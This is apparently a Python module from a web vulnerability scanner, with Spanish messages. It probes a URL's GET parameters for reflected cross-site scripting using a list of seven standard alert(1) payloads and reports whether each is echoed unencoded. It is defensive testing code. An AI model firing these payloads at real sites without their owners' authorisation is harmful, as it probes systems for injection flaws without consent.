import httpx
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

PAYLOADS = [
    ("<script>alert(1)</script>", "script tag clásico"),
    ("<img src=x onerror=alert(1)>", "img onerror"),
    ('"><script>alert(1)</script>', "rompe atributo + script"),
    ("javascript:alert(1)", "protocolo javascript"),
    ("<svg onload=alert(1)>", "SVG onload"),
    ("'><img src=x onerror=alert(1)>", "comilla + img"),
    ("<body onload=alert(1)>", "body onload"),
]


async def run(url: str):
    yield "info", f"Probando XSS reflejado en {url}..."

    parsed = urlparse(url)
    params = parse_qs(parsed.query, keep_blank_values=True)

    if not params:
        yield "warn", "No se detectaron parámetros GET. Prueba con una URL como: https://ejemplo.com/buscar?q=test"
        return

    yield "info", f"Parámetros encontrados: {list(params.keys())}"
    found = 0

    async with httpx.AsyncClient(timeout=10, follow_redirects=True) as client:
        for param in params:
            yield "info", f"--- Probando parámetro: {param} ---"
            for payload, desc in PAYLOADS:
                test_params = {k: v[0] for k, v in params.items()}
                test_params[param] = payload

                new_query = urlencode(test_params)
                test_url = urlunparse(parsed._replace(query=new_query))

                try:
                    r = await client.get(test_url)
                except Exception:
                    continue

                content_type = r.headers.get("content-type", "")
                if "text/html" not in content_type:
                    continue

                if payload in r.text:
                    yield "fail", f"XSS REFLEJADO [{desc}]: payload sin encodear en la respuesta."
                    found += 1
                elif payload.lower() in r.text.lower():
                    yield "warn", f"[{desc}]: payload reflejado (posiblemente parcialmente encodado) — revisar."
                elif any(p in r.text for p in ["&lt;script&gt;", "%3Cscript%3E"]):
                    yield "pass", f"[{desc}]: payload encodado correctamente en la respuesta."

    if found == 0:
        yield "pass", "No se detectó XSS reflejado obvio (prueba superficial — no garantiza ausencia)."
    else:
        yield "fail", f"{found} payload(s) XSS reflejados sin encodar detectados."
